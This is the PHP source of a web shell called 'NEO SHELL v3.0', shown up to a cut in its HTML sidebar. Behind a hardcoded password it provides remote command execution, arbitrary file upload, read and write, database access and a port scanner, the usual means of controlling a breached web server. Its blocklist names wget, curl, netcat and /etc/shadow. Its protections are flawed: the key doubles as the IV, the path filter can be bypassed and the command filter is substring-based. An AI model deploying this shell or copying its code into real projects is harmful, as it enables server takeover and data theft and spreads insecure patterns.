<?php
session_start();
ob_start();
error_reporting(0);

// ==================== KONFIGURASI ====================
define('SHELL_PASSWORD', 'admin123'); // Ganti dengan password kuat
define('SESSION_TIMEOUT', 1800); // 30 menit
define('ENCRYPTION_KEY', 'cybersufi'); // Untuk enkripsi data
define('LOG_FILE', '/tmp/shell_access.log');
define('MAX_FILE_SIZE', 100 * 1024 * 1024); // 100MB max upload
define('ALLOWED_EXTENSIONS', ['php', 'txt', 'js', 'css', 'html', 'json', 'xml', 'sql', 'jpg', 'png', 'gif']);
define('BLOCKED_COMMANDS', ['rm -rf', 'mkfs', 'dd', 'chmod 777', 'wget', 'curl', 'nc', 'netcat']);
define('BLOCKED_PATTERNS', ['/etc/passwd', '/etc/shadow', '/root/', 'proc/self']);

// ==================== KEAMANAN ====================
function secure_session() {
    if (!isset($_SESSION['shell_auth']) || $_SESSION['shell_auth'] !== true) {
        die('Access Denied');
    }
    
    // Session hijacking protection
    if ($_SESSION['user_ip'] !== $_SERVER['REMOTE_ADDR']) {
        session_destroy();
        die('Security Violation Detected');
    }
    
    // Session timeout
    if (isset($_SESSION['last_activity']) && (time() - $_SESSION['last_activity'] > SESSION_TIMEOUT)) {
        session_destroy();
        die('Session Expired');
    }
    $_SESSION['last_activity'] = time();
}

function encrypt($data) {
    return base64_encode(openssl_encrypt($data, 'AES-256-CBC', ENCRYPTION_KEY, 0, substr(ENCRYPTION_KEY, 0, 16)));
}

function decrypt($data) {
    return openssl_decrypt(base64_decode($data), 'AES-256-CBC', ENCRYPTION_KEY, 0, substr(ENCRYPTION_KEY, 0, 16));
}

function log_action($action) {
    $log = date('Y-m-d H:i:s') . " | " . $_SERVER['REMOTE_ADDR'] . " | " . 
           $_SESSION['username'] . " | " . $action . " | " . $_SERVER['HTTP_USER_AGENT'] . PHP_EOL;
    @file_put_contents(LOG_FILE, $log, FILE_APPEND | LOCK_EX);
}

function sanitize_path($path) {
    $path = str_replace(['../', './', '..\\', '.\\'], '', $path);
    $path = preg_replace('/\/+/', '/', $path);
    return $path;
}

function safe_exec($cmd) {
    global $blocked_patterns, $blocked_commands;
    
    // Check for blocked commands
    foreach (BLOCKED_COMMANDS as $blocked) {
        if (stripos($cmd, $blocked) !== false) {
            return "Command blocked for security reasons";
        }
    }
    
    // Check for blocked patterns
    foreach (BLOCKED_PATTERNS as $pattern) {
        if (strpos($cmd, $pattern) !== false) {
            return "Access to restricted path denied";
        }
    }
    
    // Escape shell arguments
    $cmd = escapeshellcmd($cmd);
    
    // Execute command with limited time
    $descriptorspec = array(
        0 => array("pipe", "r"),
        1 => array("pipe", "w"),
        2 => array("pipe", "w")
    );
    
    $process = proc_open($cmd, $descriptorspec, $pipes);
    
    if (is_resource($process)) {
        fclose($pipes[0]);
        
        $output = stream_get_contents($pipes[1]);
        $error = stream_get_contents($pipes[2]);
        
        fclose($pipes[1]);
        fclose($pipes[2]);
        
        proc_close($process);
        
        return $output . ($error ? "\nErrors:\n" . $error : '');
    }
    
    return "Failed to execute command";
}

// ==================== AUTHENTIKASI ====================
if (isset($_POST['login'])) {
    $password = $_POST['password'] ?? '';
    
    if (password_verify($password, password_hash(SHELL_PASSWORD, PASSWORD_DEFAULT))) {
        $_SESSION['shell_auth'] = true;
        $_SESSION['user_ip'] = $_SERVER['REMOTE_ADDR'];
        $_SESSION['username'] = 'admin';
        $_SESSION['last_activity'] = time();
        $_SESSION['theme'] = 'dark';
        $_SESSION['working_dir'] = getcwd();
        
        log_action('LOGIN_SUCCESS');
        header('Location: ?');
        exit();
    } else {
        log_action('LOGIN_FAILED');
        $error = "Invalid password!";
    }
}

if (!isset($_SESSION['shell_auth']) || $_SESSION['shell_auth'] !== true) {
    // Show login form
    ?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>🔐 Secure Web Shell Login</title>
    <link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;700&family=Inter:wght@300;400;600&display=swap" rel="stylesheet">
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body {
            font-family: 'Inter', sans-serif;
            background: linear-gradient(135deg, #667eea 0%, #764ba2 100%);
            min-height: 100vh;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 20px;
        }
        .login-container {
            background: rgba(255, 255, 255, 0.1);
            backdrop-filter: blur(20px);
            border-radius: 20px;
            padding: 40px;
            width: 100%;
            max-width: 400px;
            border: 1px solid rgba(255, 255, 255, 0.2);
            box-shadow: 0 20px 60px rgba(0, 0, 0, 0.3);
        }
        .logo {
            text-align: center;
            margin-bottom: 30px;
        }
        .logo i {
            font-size: 48px;
            color: #fff;
            margin-bottom: 15px;
        }
        .logo h1 {
            color: white;
            font-size: 24px;
            font-weight: 600;
            letter-spacing: 1px;
        }
        .logo p {
            color: rgba(255, 255, 255, 0.7);
            font-size: 14px;
            margin-top: 5px;
        }
        .form-group {
            margin-bottom: 20px;
        }
        .form-group label {
            display: block;
            color: rgba(255, 255, 255, 0.9);
            margin-bottom: 8px;
            font-size: 14px;
            font-weight: 500;
        }
        .form-control {
            width: 100%;
            padding: 12px 20px;
            background: rgba(255, 255, 255, 0.1);
            border: 1px solid rgba(255, 255, 255, 0.2);
            border-radius: 10px;
            color: white;
            font-size: 16px;
            transition: all 0.3s;
            font-family: 'JetBrains Mono', monospace;
        }
        .form-control:focus {
            outline: none;
            border-color: #667eea;
            background: rgba(255, 255, 255, 0.15);
        }
        .form-control::placeholder {
            color: rgba(255, 255, 255, 0.5);
        }
        .btn-login {
            width: 100%;
            padding: 14px;
            background: linear-gradient(135deg, #43e97b 0%, #38f9d7 100%);
            border: none;
            border-radius: 10px;
            color: #000;
            font-size: 16px;
            font-weight: 600;
            cursor: pointer;
            transition: all 0.3s;
            margin-top: 10px;
        }
        .btn-login:hover {
            transform: translateY(-2px);
            box-shadow: 0 10px 20px rgba(67, 233, 123, 0.3);
        }
        .error {
            background: rgba(231, 76, 60, 0.2);
            border: 1px solid rgba(231, 76, 60, 0.4);
            color: #ff6b6b;
            padding: 12px;
            border-radius: 10px;
            margin-bottom: 20px;
            font-size: 14px;
            text-align: center;
        }
        .security-info {
            margin-top: 20px;
            padding: 15px;
            background: rgba(0, 0, 0, 0.2);
            border-radius: 10px;
            text-align: center;
            color: rgba(255, 255, 255, 0.6);
            font-size: 12px;
        }
        .security-info i {
            margin-right: 5px;
        }
    </style>
</head>
<body>
    <div class="login-container">
        <div class="logo">
            <i>🔒</i>
            <h1>NEO SHELL</h1>
            <p>Secure Web Shell v3.0</p>
        </div>
        
        <?php if (isset($error)): ?>
        <div class="error">
            <i>⚠️</i> <?php echo htmlspecialchars($error); ?>
        </div>
        <?php endif; ?>
        
        <form method="POST" action="">
            <div class="form-group">
                <label>Enter Access Password</label>
                <input type="password" name="password" class="form-control" placeholder="••••••••" required autofocus>
            </div>
            <button type="submit" name="login" class="btn-login">
                <i>🚀</i> ACCESS SHELL
            </button>
        </form>
        
        <div class="security-info">
            <i>🔐</i> Secure HTTPS Connection • Encrypted Session • Activity Logged
        </div>
    </div>
</body>
</html>
    <?php
    exit();
}

// ==================== VERIFIKASI SESI ====================
secure_session();

// ==================== VARIABLES ====================
$action = $_GET['action'] ?? 'dashboard';
$current_dir = $_SESSION['working_dir'] ?? getcwd();
$command = $_POST['command'] ?? '';
$ajax = isset($_SERVER['HTTP_X_REQUESTED_WITH']) && 
        strtolower($_SERVER['HTTP_X_REQUESTED_WITH']) == 'xmlhttprequest';

// ==================== FUNGSI UTAMA ====================
function get_server_info() {
    $info = [];
    
    // System Info
    $info['hostname'] = gethostname();
    $info['os'] = php_uname('s') . ' ' . php_uname('r');
    $info['server'] = $_SERVER['SERVER_SOFTWARE'] ?? 'Unknown';
    $info['php_version'] = phpversion();
    
    // Load average
    $load = sys_getloadavg();
    $info['load'] = $load[0] . ' ' . $load[1] . ' ' . $load[2];
    
    // Memory
    $mem = @shell_exec("free -m");
    if ($mem) {
        $mem = explode("\n", $mem);
        if (isset($mem[1])) {
            $mem = preg_split('/\s+/', $mem[1]);
            $info['memory'] = [
                'total' => $mem[1] . ' MB',
                'used' => $mem[2] . ' MB',
                'free' => $mem[3] . ' MB',
                'percent' => round(($mem[2] / $mem[1]) * 100, 2)
            ];
        }
    }
    
    // Disk
    $disk = disk_free_space("/");
    $disk_total = disk_total_space("/");
    $info['disk'] = [
        'free' => round($disk / (1024*1024*1024), 2) . ' GB',
        'total' => round($disk_total / (1024*1024*1024), 2) . ' GB',
        'percent' => round((1 - ($disk / $disk_total)) * 100, 2)
    ];
    
    // Uptime
    $uptime = @shell_exec("uptime -p");
    $info['uptime'] = $uptime ? trim($uptime) : 'Unknown';
    
    // IP Info
    $info['server_ip'] = $_SERVER['SERVER_ADDR'] ?? 'Unknown';
    $info['client_ip'] = $_SERVER['REMOTE_ADDR'];
    $info['user_agent'] = $_SERVER['HTTP_USER_AGENT'];
    
    return $info;
}

function list_directory($dir) {
    $files = [];
    $dir = sanitize_path($dir);
    
    if (!is_dir($dir)) {
        return ['error' => 'Directory not found'];
    }
    
    $items = scandir($dir);
    
    foreach ($items as $item) {
        if ($item == '.' || $item == '..') continue;
        
        $path = $dir . '/' . $item;
        $stat = @stat($path);
        
        $files[] = [
            'name' => $item,
            'path' => $path,
            'type' => is_dir($path) ? 'dir' : (is_link($path) ? 'link' : 'file'),
            'size' => is_file($path) ? format_size(filesize($path)) : '-',
            'perms' => substr(sprintf('%o', fileperms($path)), -4),
            'owner' => $stat ? $stat['uid'] : '-',
            'group' => $stat ? $stat['gid'] : '-',
            'mtime' => date('Y-m-d H:i:s', filemtime($path)),
            'readable' => is_readable($path),
            'writable' => is_writable($path),
            'executable' => is_executable($path)
        ];
    }
    
    return $files;
}

function format_size($bytes) {
    $units = ['B', 'KB', 'MB', 'GB', 'TB'];
    $bytes = max($bytes, 0);
    $pow = floor(($bytes ? log($bytes) : 0) / log(1024));
    $pow = min($pow, count($units) - 1);
    $bytes /= pow(1024, $pow);
    return round($bytes, 2) . ' ' . $units[$pow];
}

// ==================== PROSES ACTION ====================
switch ($action) {
    case 'execute':
        if ($command) {
            log_action("COMMAND_EXECUTE: " . substr($command, 0, 100));
            $output = safe_exec("cd " . escapeshellarg($current_dir) . " && " . $command . " 2>&1");
            
            if ($ajax) {
                echo json_encode([
                    'output' => htmlspecialchars($output),
                    'dir' => $current_dir,
                    'user' => get_current_user()
                ]);
                exit();
            }
        }
        break;
        
    case 'file_manager':
        $path = $_GET['path'] ?? $current_dir;
        $path = sanitize_path($path);
        
        if (isset($_POST['upload'])) {
            if (isset($_FILES['file'])) {
                $target = $path . '/' . basename($_FILES['file']['name']);
                if (move_uploaded_file($_FILES['file']['tmp_name'], $target)) {
                    $message = "File uploaded successfully";
                } else {
                    $message = "Upload failed";
                }
            }
        }
        
        $files = list_directory($path);
        break;
        
    case 'edit_file':
        $file = $_GET['file'] ?? '';
        $file = sanitize_path($file);
        
        if (isset($_POST['save'])) {
            $content = $_POST['content'] ?? '';
            if (file_put_contents($file, $content)) {
                $message = "File saved successfully";
            } else {
                $message = "Failed to save file";
            }
        }
        
        $content = is_file($file) ? file_get_contents($file) : '';
        break;
        
    case 'database':
        // Database management (simplified)
        $db_host = $_POST['host'] ?? 'localhost';
        $db_user = $_POST['user'] ?? '';
        $db_pass = $_POST['pass'] ?? '';
        $db_name = $_POST['db'] ?? '';
        
        if ($db_host && $db_user && $db_name) {
            try {
                $pdo = new PDO("mysql:host=$db_host;dbname=$db_name", $db_user, $db_pass);
                $tables = $pdo->query("SHOW TABLES")->fetchAll(PDO::FETCH_COLUMN);
                $db_info = $pdo->getAttribute(PDO::ATTR_SERVER_VERSION);
            } catch (Exception $e) {
                $db_error = $e->getMessage();
            }
        }
        break;
        
    case 'scan_ports':
        $host = $_GET['host'] ?? 'localhost';
        $ports = $_GET['ports'] ?? '20,21,22,80,443,3306,8080';
        $port_list = explode(',', $ports);
        $results = [];
        
        foreach ($port_list as $port) {
            $port = trim($port);
            $connection = @fsockopen($host, $port, $errno, $errstr, 1);
            if (is_resource($connection)) {
                $results[$port] = 'OPEN';
                fclose($connection);
            } else {
                $results[$port] = 'CLOSED';
            }
        }
        break;
        
    case 'process_manager':
        $processes = safe_exec("ps aux --sort=-%cpu | head -20");
        break;
        
    case 'backup':
        $source = $_GET['source'] ?? $current_dir;
        $backup_name = 'backup_' . date('Ymd_His') . '.tar.gz';
        $command = "tar -czf /tmp/$backup_name " . escapeshellarg($source) . " 2>&1";
        $output = safe_exec($command);
        $message = "Backup created: /tmp/$backup_name";
        break;
}

// ==================== TAMPILAN WEB SHELL ====================
if (!$ajax):
?>
<!DOCTYPE html>
<html lang="en" data-theme="<?php echo $_SESSION['theme'] ?? 'dark'; ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>🚀 NEO SHELL v3.0 - <?php echo htmlspecialchars($current_dir); ?></title>
    <link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;700&family=Inter:wght@300;400;600&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.0.0/css/all.min.css">
    <script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.6.0/jquery.min.js"></script>
    <script src="https://cdnjs.cloudflare.com/ajax/libs/ace/1.4.14/ace.js"></script>
    <style>
        :root {
            --bg-primary: #0a0a0a;
            --bg-secondary: #1a1a1a;
            --bg-tertiary: #2a2a2a;
            --text-primary: #ffffff;
            --text-secondary: #b0b0b0;
            --text-tertiary: #888888;
            --accent: #00ff88;
            --accent-secondary: #0088ff;
            --danger: #ff5555;
            --warning: #ffaa00;
            --success: #00ff88;
            --border: #333333;
            --radius: 8px;
            --shadow: 0 10px 30px rgba(0, 0, 0, 0.3);
            --transition: all 0.3s ease;
        }
        
        [data-theme="light"] {
            --bg-primary: #ffffff;
            --bg-secondary: #f5f5f5;
            --bg-tertiary: #e0e0e0;
            --text-primary: #000000;
            --text-secondary: #555555;
            --text-tertiary: #888888;
            --border: #dddddd;
        }
        
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }
        
        body {
            font-family: 'Inter', sans-serif;
            background: var(--bg-primary);
            color: var(--text-primary);
            line-height: 1.6;
            overflow-x: hidden;
            min-height: 100vh;
        }
        
        .container {
            display: flex;
            min-height: 100vh;
        }
        
        /* Sidebar */
        .sidebar {
            width: 280px;
            background: var(--bg-secondary);
            border-right: 1px solid var(--border);
            display: flex;
            flex-direction: column;
            transition: var(--transition);
        }
        
        .sidebar-header {
            padding: 20px;
            border-bottom: 1px solid var(--border);
        }
        
        .logo {
            display: flex;
            align-items: center;
            gap: 10px;
            font-size: 20px;
            font-weight: 700;
            color: var(--accent);
            font-family: 'JetBrains Mono', monospace;
        }
        
        .user-info {
            margin-top: 15px;
            padding: 10px;
            background: var(--bg-tertiary);
            border-radius: var(--radius);
            font-size: 12px;
        }
        
        .nav {
            list-style: none;
            padding: 20px 0;
            flex-grow: 1;
        }
        
        .nav-item {
            margin-bottom: 5px;
        }
        
        .nav-link {
            display: flex;
            align-items: center;
            gap: 12px;
            padding: 12px 20px;
            color: var(--text-secondary);
            text-decoration: none;
            transition: var(--transition);
            font-size: 14px;
            border-left: 3px solid transparent;
        }
        
        .nav-link:hover, .nav-link.active {
            background: var(--bg-tertiary);
            color: var(--text-primary);
            border-left-color: var(--accent);
        }
        
        .nav-link i {
            width: 20px;
            text-align: center;
        }
        
        /* Main Content */
        .main-content {
            flex-grow: 1;
            display: flex;
            flex-direction: column;
            overflow: hidden;
        }
        
        .top-bar {
            padding: 15px 20px;
            background: var(--bg-secondary);
            border-bottom: 1px solid var(--border);
            display: flex;
            justify-content: space-between;
            align-items: center;
        }
        
        .breadcrumb {
            font-family: 'JetBrains Mono', monospace;
            font-size: 14px;
            color: var(--text-tertiary);
        }
        
        .controls {
            display: flex;
            gap: 10px;
        }
        
        .btn {
            padding: 8px 16px;
            background: var(--bg-tertiary);
            border: 1px solid var(--border);
            border-radius: var(--radius);
            color: var(--text-primary);
            cursor: pointer;
            transition: var(--transition);
            font-size: 13px;
            font-family: 'Inter', sans-serif;
        }
        
        .btn:hover {
            background: var(--accent);
            color: var(--bg-primary);
        }
        
        .btn-primary {
            background: var(--accent);
            color: var(--bg-primary);
            border-color: var(--accent);
        }
        
        .btn-danger {
            background: var(--danger);
            color: white;
            border-color: var(--danger);
        }
        
        /* Tab Content */
        .tab-content {
            flex-grow: 1;
            padding: 20px;
            overflow-y: auto;
        }
        
        .tab-pane {
            display: none;
        }
        
        .tab-pane.active {
            display: block;
            animation: fadeIn 0.3s ease;
        }
        
        @keyframes fadeIn {
            from { opacity: 0; transform: translateY(10px); }
            to { opacity: 1; transform: translateY(0); }
        }
        
        /* Terminal */
        .terminal-container {
            background: #000;
            border-radius: var(--radius);
            overflow: hidden;
            margin-bottom: 20px;
            border: 1px solid var(--border);
        }
        
        .terminal-header {
            background: #1a1a1a;
            padding: 10px 15px;
            display: flex;
            justify-content: space-between;
            align-items: center;
            border-bottom: 1px solid var(--border);
        }
        
        .terminal-title {
            font-family: 'JetBrains Mono', monospace;
            font-size: 12px;
            color: var(--text-tertiary);
        }
        
        .terminal-controls {
            display: flex;
            gap: 5px;
        }
        
        .terminal-body {
            padding: 15px;
            min-height: 300px;
            max-height: 500px;
            overflow-y: auto;
            font-family: 'JetBrains Mono', monospace;
            font-size: 14px;
            line-height: 1.4;
        }
        
        .prompt {
            display: flex;
            align-items: center;
            margin-bottom: 10px;
        }
        
        .prompt-user {
            color: var(--accent);
            margin-right: 5px;
        }
        
        .prompt-dir {
            color: var(--accent-secondary);
            margin-right: 5px;
        }
        
        .prompt-symbol {
            color: var(--success);
            margin-right: 10px;
        }
        
        #command-input {
            flex-grow: 1;
            background: transparent;
            border: none;
            color: var(--text-primary);
            font-family: 'JetBrains Mono', monospace;
            font-size: 14px;
            outline: none;
        }
        
        .output {
            margin-top: 10px;
            color: var(--text-secondary);
            white-space: pre-wrap;
            word-break: break-all;
        }
        
        /* File Manager */
        .file-manager {
            display: grid;
            grid-template-columns: repeat(auto-fill, minmax(180px, 1fr));
            gap: 15px;
        }
        
        .file-item {
            background: var(--bg-secondary);
            border: 1px solid var(--border);
            border-radius: var(--radius);
            padding: 15px;
            cursor: pointer;
            transition: var(--transition);
            position: relative;
        }
        
        .file-item:hover {
            transform: translateY(-2px);
            box-shadow: var(--shadow);
            border-color: var(--accent);
        }
        
        .file-icon {
            font-size: 32px;
            margin-bottom: 10px;
            text-align: center;
        }
        
        .file-icon.folder {
            color: var(--accent-secondary);
        }
        
        .file-icon.file {
            color: var(--text-secondary);
        }
        
        .file-name {
            font-size: 13px;
            font-weight: 500;
            margin-bottom: 5px;
            word-break: break-all;
        }
        
        .file-meta {
            font-size: 11px;
            color: var(--text-tertiary);
        }
        
        .context-menu {
            position: fixed;
            background: var(--bg-secondary);
            border: 1px solid var(--border);
            border-radius: var(--radius);
            padding: 10px 0;
            min-width: 200px;
            box-shadow: var(--shadow);
            display: none;
            z-index: 1000;
        }
        
        .context-menu-item {
            padding: 8px 15px;
            cursor: pointer;
            transition: var(--transition);
            font-size: 14px;
        }
        
        .context-menu-item:hover {
            background: var(--bg-tertiary);
        }
        
        /* Stats Grid */
        .stats-grid {
            display: grid;
            grid-template-columns: repeat(auto-fit, minmax(250px, 1fr));
            gap: 20px;
            margin-bottom: 30px;
        }
        
        .stat-card {
            background: var(--bg-secondary);
            border-radius: var(--radius);
            padding: 20px;
            border: 1px solid var(--border);
        }
        
        .stat-header {
            display: flex;
            justify-content: space-between;
            align-items: center;
            margin-bottom: 15px;
        }
        
        .stat-title {
            font-size: 14px;
            color: var(--text-tertiary);
            text-transform: uppercase;
            letter-spacing: 1px;
        }
        
        .stat-value {
            font-size: 24px;
            font-weight: 700;
            color: var(--accent);
            font-family: 'JetBrains Mono', monospace;
        }
        
        .progress-bar {
            height: 6px;
            background: var(--bg-tertiary);
            border-radius: 3px;
            overflow: hidden;
            margin-top: 10px;
        }
        
        .progress-fill {
            height: 100%;
            background: linear-gradient(90deg, var(--accent), var(--accent-secondary));
            border-radius: 3px;
            transition: width 1s ease;
        }
        
        /* Code Editor */
        .editor-container {
            height: 500px;
            border: 1px solid var(--border);
            border-radius: var(--radius);
            overflow: hidden;
        }
        
        #editor {
            width: 100%;
            height: 100%;
        }
        
        /* Process Table */
        .process-table {
            width: 100%;
            border-collapse: collapse;
            font-size: 13px;
        }
        
        .process-table th {
            background: var(--bg-tertiary);
            padding: 12px;
            text-align: left;
            font-weight: 600;
            border-bottom: 2px solid var(--border);
        }
        
        .process-table td {
            padding: 10px 12px;
            border-bottom: 1px solid var(--border);
        }
        
        .process-table tr:hover {
            background: var(--bg-tertiary);
        }
        
        /* Notifications */
        .notification {
            position: fixed;
            top: 20px;
            right: 20px;
            background: var(--bg-secondary);
            border: 1px solid var(--border);
            border-radius: var(--radius);
            padding: 15px 20px;
            min-width: 300px;
            box-shadow: var(--shadow);
            transform: translateX(400px);
            transition: transform 0.3s ease;
            z-index: 9999;
        }
        
        .notification.show {
            transform: translateX(0);
        }
        
        .notification.success {
            border-left: 4px solid var(--success);
        }
        
        .notification.error {
            border-left: 4px solid var(--danger);
        }
        
        /* Responsive */
        @media (max-width: 1024px) {
            .container {
                flex-direction: column;
            }
            
            .sidebar {
                width: 100%;
                height: auto;
            }
        }
        
        /* Animations */
        .pulse {
            animation: pulse 2s infinite;
        }
        
        @keyframes pulse {
            0% { opacity: 1; }
            50% { opacity: 0.7; }
            100% { opacity: 1; }
        }
        
        .blink {
            animation: blink 1s infinite;
        }
        
        @keyframes blink {
            0%, 100% { opacity: 1; }
            50% { opacity: 0; }
        }
    </style>
</head>
<body>
    <div class="container">
        <!-- Sidebar -->
        <div class="sidebar">
            <div class="sidebar-header">
                <div class="logo">
                    <i class="fas fa-rocket"></i>
                    <span>NEO SHELL</span>
                </div>
                <div class="user-info">
                    <div><i class="fas fa-user"></i> <?php echo htmlspecialchars(get_current_user()); ?></div>
                    <div><i class="fas fa-globe"></i> <?php echo htmlspecialchars($_SERVER['REMOTE_ADDR']); ?></div>
                    <div><i class="fas fa-clock"></i> <?php echo date('H:i:s'); ?></div>
                </div>
            </div>
            
            <ul class="nav">
                <li class="nav-item">
                    <a href="#" class="nav-link active" data-tab="dashboard">
                        <i class="fas fa-tachometer-alt"></i>
                        <span>Dashboard</span>
                    </a>
                </li>
                <li class="nav-item">
                    <a href="#" class="nav-link" data-tab="terminal">
                        <i class="fas fa-terminal"></i>
                        <span>Terminal</span>
                    </a>
                </li>
                <li class="nav-item">
                    <a href="#" class="nav-link" data-tab="files">
                        <i class="fas fa-folder"></i>
                        <span>File Manager</span>
                    </a>
                </li>
                <li class="nav-item">
                    <a href="#" class="nav-link" data-tab="editor">
                        <i class="fas fa-edit"></i>
                        <span>Code Editor</span>
                    </a>
                </li>
                <li class="nav-item">
                    <a href="#" class="nav-link" data-tab="database">
                        <i class="fas fa-database"></i>
                        <span>Database</span>
                    </a>
                </li>
                <li class="nav-item">
                    <a href="#" class="nav-link" data-tab="network">
                        <i class="fas fa-network-wired"></i>
                        <span>Network Tools</span>
                    </a>
                </li>
                <li class="nav-item">
                    <a href="#" class="nav-link" data-tab="processes">
                        <i class="fas fa-tasks"></i>
                        <span>Process Manager</span>
                    </a>
                </li>
                <li class="nav-item">
                    <a href="#" class="nav-link" data-tab="backup">
                        <i class="fas fa-save"></i>
                        <span>Backup Manager</span>
                    </a>
                </li>
                <li class="nav-item">
                    <a href="#" class="nav-link" data-tab="settings">
                        <i class="fas fa-cog"></i>
                        <span>Settings</span>
                    </a>
                </li>
            </ul>
            
            <div style="padding: 20px; border-top: 1px solid var(--border);">